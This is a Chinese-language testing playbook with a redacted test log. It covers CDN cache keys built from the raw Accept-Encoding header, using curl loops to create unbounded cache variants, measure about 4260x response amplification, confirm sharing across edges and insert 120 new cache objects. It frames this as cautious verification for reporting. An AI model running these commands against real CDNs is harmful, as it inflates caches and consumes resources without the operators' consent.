# 边缘 CDN 缓存键包含客户端原始 Accept-Encoding 字符串：缓存变体无界膨胀

## 适用面 / 前置条件

- 站点前置 HTTP 缓存 / CDN 边缘，静态资源响应同时带：
  - `Vary: Accept-Encoding`
  - 缓存状态头（本例 `X-Cache-Status: MISS/HIT from L1:1`、`Via: L1:1`）
  - `Cache-Control: max-age=...`、`ETag`
- 资源可回源（.js / .css 等按扩展名缓存的静态文件）。
- 能直连边缘：`curl --noproxy '*'`；多边缘时用 `--resolve HOST:443:EDGE_IP` 固定，先 `getent hosts HOST` 记录全部 A 记录。
- 全程只读 GET，限速；不要并发轰炸。容量/DoS 结论需要额外证据，见第 4 节。

## 0) 指纹与基线

```bash
T='<TARGET>'
U="https://$T/static/js/index.<hash>.js"   # 从首页 HTML 重新取当前带 hash 的资源
getent hosts "$T"
curl --noproxy '*' -sS -D - -o /dev/null "$U" \
  | grep -Ei '^(HTTP/|Vary:|Cache-Control:|ETag:|Content-Encoding:|X-Cache-Status:|Via:|Age:)'
```

判据：出现 `Vary: Accept-Encoding` + 可用的缓存状态头。
若没有 `Vary`、或 `Cache-Control: no-store/no-cache`、或不是静态扩展名 → 这条路线不成立。

## 1) 核心验证：语义等价、字节不同的 AE 串各自成键

```bash
for i in $(seq 81 100); do
  q="0.$i"
  for r in 1 2; do
    printf 'q=%-6s r%s  ' "$q" "$r"
    curl --noproxy '*' -sS -o /dev/null -D - \
      -H "Accept-Encoding: gzip;q=$q" "$U" \
    | awk 'BEGIN{IGNORECASE=1}
           /^HTTP\//{printf "%s ",$2}
           /^X-Cache-Status:/{printf "%s %s %s ",$2,$3,$4}
           /^Content-Length:/{printf "len=%s ",$2}
           END{print ""}'
  done
done
```

- 阳性：每个新 q 值第一次 `MISS`、第二次 `HIT`；不同 q 之间互不命中；body 长度与 ETag 相同。
  本例：20/20 组 `gzip;q=0.81…0.820` 均 MISS→HIT，恒 168114B / `W/"6acf620d-909ec"`。
- 交叉验证明显等价的写法：`gzip ;q=1`、`gzip;q=1.0`、`deflate, gzip`、`identity, gzip`。
  若它们也各自 MISS→HIT，说明边缘按原始字符串取键，未做语义归一化。

## 2) 未知 token → identity 整包入库（放大倍数最高）

```bash
curl --noproxy '*' -sS -o /dev/null -D - \
  -w '\nreq_bytes=%{size_request} resp_bytes=%{size_download}\n' \
  -H 'Accept-Encoding: x-junk-<TAG>-1' "$U"
```

- 阳性：首次 `MISS`、再次 `HIT`；`Content-Length` 等于未压缩大小。
  本例：index.js identity 592364B，而 gzip 表示仅 168114B。
- 放大计算：请求 ~139B → 592364B ≈ **4260×**；gzip 变体 168114B ≈ 1200×。
- 超长 AE（如 2000 字符）也常被当作未知 token 处理，但部分边缘/WAF 会 400/431，先小步试。

## 3) 多边缘是否共享同一缓存簇

```bash
# 先在 edge1 建一个全新变体
curl --noproxy '*' --resolve "$T:443:EDGE1" \
  -H 'Accept-Encoding: gzip;q=0.777-<TAG>' -o /dev/null -D - "$U" \
  | grep -i x-cache-status

# 立刻在 edge2 读同一变体（edge2 从未收到过）
curl --noproxy '*' --resolve "$T:443:EDGE2" \
  -H 'Accept-Encoding: gzip;q=0.777-<TAG>' -o /dev/null -D - "$U" \
  | grep -i x-cache-status
```

- 阳性：edge2 直接 `HIT from L1:1` → 变体在整个边缘簇共享，一次插入全局生效。

## 4) 持久性 / 淘汰观察（只做小规模）

```bash
# 灌入 120 条不同 AE 的廉价对象（小的静态文件），再回取旧变体
for i in $(seq 1 120); do
  curl --noproxy '*' -sS -o /dev/null \
    -H "Accept-Encoding: evict-<TAG>-$i" "https://$T/ev<TAG>-$i.ico"
done
curl --noproxy '*' -sS -o /dev/null -D - \
  -H 'Accept-Encoding: gzip;q=0.81' "$U" | grep -i x-cache-status
```

- 本例在 ~150 条额外对象规模下旧变体仍全部 HIT，未见淘汰。
- **不要据此宣称缓存耗尽 DoS**：容量上限未触达、未观察到合法对象被淘汰时，只能按配置缺陷 / 资源放大定级（CWE-770 / CWE-525 类，Low）。
- 只有能证明合法对象被淘汰或容量被打满，才升级为可用性风险。

## 5) 判定表

| 现象 | 结论 |
|---|---|
| 每个字节不同的 AE 都 MISS→HIT，body/ETag 相同 | 缓存键未归一化，成立 |
| 第一次就 HIT（所有 q 值） | 边缘已归一化 AE，不成立 |
| 无 Vary / no-store / 非静态扩展名 | 不进该缓存，不成立 |
| 401/403/400/431 | 被 WAF/网关拦，换短 token 或放弃 |
| 只发一次请求 | 无法区分“未缓存”与“缓存键不同”，必须 MISS→HIT 两步 |

## 失败常见原因

- 平台代理改写请求头/回包：必须 `--noproxy '*'`，必要时 `--resolve` 固定边缘。
- 资源 URL 过期（hash 变更）→ 404 / SPA 回落；从当前首页重新提取。
- 边缘有 UA/Referer 白名单，curl 被当爬虫；补浏览器 UA 再试。
- 没有 `X-Cache-Status` 时可换 `Age`、`CF-Cache-Status`、`X-Cache`，但要先确认是缓存层而非源站回显。
- 响应头里 `Vary` 重复出现是正常的，不要因此误判。

## 实测记录（脱敏）

- 目标静态资源：index.<hash>.js（identity 592,364B / gzip 168,114B）、chunk-vendors.js（gzip 555,175B）、index.<hash>.css（96,505B）。
- 20/20 组 `gzip;q=0.81…0.820` 均 MISS→HIT；未知 token `x-junk-*` 存 592,364B identity；请求 139B。
- 两个边缘 66.203.151.121 / 66.203.148.85 共享同一缓存簇。
- 插入 120 条新对象后旧变体仍 HIT；未触达容量阈值，未观察到合法对象被淘汰。
